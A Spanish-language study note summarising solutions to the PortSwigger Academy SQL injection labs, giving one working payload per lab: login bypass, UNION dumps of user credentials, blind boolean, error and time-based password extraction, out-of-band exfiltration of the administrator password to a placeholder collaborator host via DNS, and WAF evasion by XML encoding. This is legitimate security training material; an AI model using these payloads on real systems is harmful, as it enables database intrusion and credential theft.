---
tipo: fuente
autor: "PortSwigger"
url: "https://portswigger.net/web-security/sql-injection"
formato: curso
leido: 
aliases:
  - PortSwigger SQLi
tags:
  - dominio/web
---

# @portswigger-sqli-labs

## De qué va

Academy de PortSwigger, módulo **SQL injection**. Los labs recorren los ejes de [[MOC - SQL injection]] uno por uno: canal de extracción (UNION → errores → ciego booleano → ciego temporal → fuera de banda), motor (MySQL/MSSQL/Oracle/Postgres) y obstáculo (WAF, filtro XML). Es el banco de pruebas de la descomposición del dominio.

El criterio de *cuándo cada canal* vive en el MOC; acá quedan los pasos y el payload que funcionó. Payload de lab no caduca; las variantes por motor viven en [[Dialectos SQL - matriz de referencia]] y la evasión en [[SQLi evasión - matriz de referencia]].

## Progresión del módulo

Datos ocultos y login bypass (inyección básica) → UNION (columnas, tipo, otras tablas, varios valores) → enumerar esquema por motor → ciego (booleano, errores, visible, temporal) → fuera de banda (DNS, exfil) → bypass de WAF por codificación XML.

## Labs

### SQL injection in WHERE clause allowing retrieval of hidden data

> [!example]- Solución
> **Aísla:** inyección en cláusula WHERE → [[MOC - SQL injection]]
> `?category=Gifts'+OR+1=1--` → la condición siempre verdadera devuelve también los productos no publicados.

^where-hidden-data

### SQL injection allowing login bypass

> [!example]- Solución
> **Aísla:** inyección en autenticación
> Usuario `administrator'--`, password cualquiera. El `--` comenta el chequeo de contraseña.

^login-bypass

### UNION attack, determining the number of columns

> [!example]- Solución
> **Aísla:** canal UNION → [[SQLi - canal UNION]]
> `' ORDER BY 1--`, `' ORDER BY 2--`… hasta error; o `' UNION SELECT NULL--` agregando `NULL` hasta que no haya error. El número que no falla = columnas.

^union-columnas

### UNION attack, finding a column containing text

> [!example]- Solución
> **Aísla:** [[SQLi - canal UNION]]
> Rotar la posición: `' UNION SELECT 'abc',NULL,NULL--`, luego `NULL,'abc',NULL`… La que no da error de tipo y muestra `abc` en pantalla acepta texto.

^union-columna-texto

### UNION attack, retrieving data from other tables

> [!example]- Solución
> **Aísla:** [[SQLi - canal UNION]]
> `' UNION SELECT username, password FROM users--` → vuelca credenciales en el listado.

^union-otras-tablas

### UNION attack, retrieving multiple values in a single column

> [!example]- Solución
> **Aísla:** [[SQLi - canal UNION]]
> Una sola columna de texto: concatenar. `' UNION SELECT NULL,username||'~'||password FROM users--` (Oracle/Postgres). En MySQL `CONCAT(username,'~',password)`.

^union-un-valor

### Querying the DB type and version on Oracle

> [!example]- Solución
> **Aísla:** fingerprint de motor → [[Dialectos SQL - matriz de referencia]]
> `' UNION SELECT banner, NULL FROM v$version--`. Oracle exige `FROM`, por eso `FROM dual` en consultas sin tabla.

^version-oracle

### Querying the DB type and version on MySQL and Microsoft

> [!example]- Solución
> **Aísla:** [[Dialectos SQL - matriz de referencia]]
> `' UNION SELECT @@version, NULL-- ` (ojo: en MySQL `-- ` necesita el espacio final, o usar `#`).

^version-mysql-mssql

### Listing the database contents on non-Oracle databases

> [!example]- Solución
> **Aísla:** [[SQLi - canal UNION]] + [[Dialectos SQL - matriz de referencia]]
> 1. `' UNION SELECT table_name, NULL FROM information_schema.tables--` → hallar `users_xxxx`.
> 2. `' UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name='users_xxxx'--`.
> 3. `' UNION SELECT username_col, password_col FROM users_xxxx--`.

^enum-no-oracle

### Listing the database contents on Oracle

> [!example]- Solución
> **Aísla:** [[Dialectos SQL - matriz de referencia]]
> Igual que arriba pero `FROM all_tables` y `FROM all_tab_columns WHERE table_name='…'`.

^enum-oracle

### Blind SQL injection with conditional responses

> [!example]- Solución
> **Aísla:** canal booleano ciego → [[SQLi - canal booleano ciego]]
> Cookie `TrackingId`. `…xyz' AND '1'='1` → aparece "Welcome back"; `…' AND '1'='2` → no. Extraer con `' AND SUBSTRING((SELECT password FROM users WHERE username='administrator'),1,1)='a` e Intruder sobre posición y carácter.

^ciego-booleano

### Blind SQL injection with conditional errors

> [!example]- Solución
> **Aísla:** booleano ciego vía error → [[SQLi - canal booleano ciego]]
> Oracle sin diferencia visible: forzar error solo si la condición es verdadera. `'||(SELECT CASE WHEN (SUBSTR((SELECT password FROM users WHERE username='administrator'),1,1)='a') THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'` → 500 cuando acierta.

^ciego-errores

### Visible error-based SQL injection

> [!example]- Solución
> **Aísla:** canal basado en errores → [[SQLi - canal basado en errores]]
> El error se muestra. `' AND CAST((SELECT password FROM users WHERE username='administrator') AS int)=1--` (Postgres) → el casteo falla y el mensaje revela el valor.

^error-visible

### Blind SQL injection with time delays

> [!example]- Solución
> **Aísla:** canal temporal ciego → [[SQLi - canal temporal ciego]]
> `'||pg_sleep(10)--` (Postgres). Confirma inyección por el retardo.

^ciego-temporal

### Blind SQL injection with time delays and information retrieval

> [!example]- Solución
> **Aísla:** [[SQLi - canal temporal ciego]]
> `'||(SELECT CASE WHEN (SUBSTRING(password,1,1)='a') THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users WHERE username='administrator')||'`. Intruder midiendo el tiempo de respuesta.

^ciego-temporal-info

### Blind SQL injection with out-of-band interaction

> [!example]- Solución
> **Aísla:** canal fuera de banda → [[SQLi - canal fuera de banda]]
> El `TrackingId` se ejecuta async. Oracle: `' UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % remote SYSTEM "http://BURP-COLLAB/">%remote;]>'),'/l') FROM dual--`. Confirma por el hit DNS en Collaborator.

^oob-interaccion

### Blind SQL injection with out-of-band data exfiltration

> [!example]- Solución
> **Aísla:** [[SQLi - canal fuera de banda]]
> Igual pero concatenar el secreto en el subdominio: `…SYSTEM "http://'||(SELECT password FROM users WHERE username='administrator')||'.BURP-COLLAB/"…`. El password llega como subdominio en el log DNS.

^oob-exfil

### SQL injection with filter bypass via XML encoding

> [!example]- Solución
> **Aísla:** evasión de WAF → [[SQLi evasión - matriz de referencia]]
> El `stockCheck` manda XML; el WAF bloquea `SELECT`. Con la extensión Hackvertor envolver las palabras clave en entidades HTML (`<@hex_entities>UNION SELECT …<@/hex_entities>`). El parser XML decodifica antes de que llegue a la DB; el WAF ve entidades.

^bypass-xml

## Qué me llevo

- [ ] Validar canales en lab → [[SQLi - canal UNION]] · [[SQLi - canal booleano ciego]] · [[SQLi - canal temporal ciego]] · [[SQLi - canal fuera de banda]] · [[SQLi - canal basado en errores]] (`probado:` → fecha, `contexto: portswigger-academy`)
- [ ] Sintaxis por motor nueva → [[Dialectos SQL - matriz de referencia]]
- [ ] Evasión (XML encoding, Hackvertor) → [[SQLi evasión - matriz de referencia]]

## Notas

Los labs enseñan el canal, no la decisión de cuándo usarlo — esa parte se escribe uno. Es la diferencia entre material de origen y zettel. No hay lab de inyección de segundo orden en este módulo; [[SQLi - inyección de segundo orden]] sale de otras fuentes.
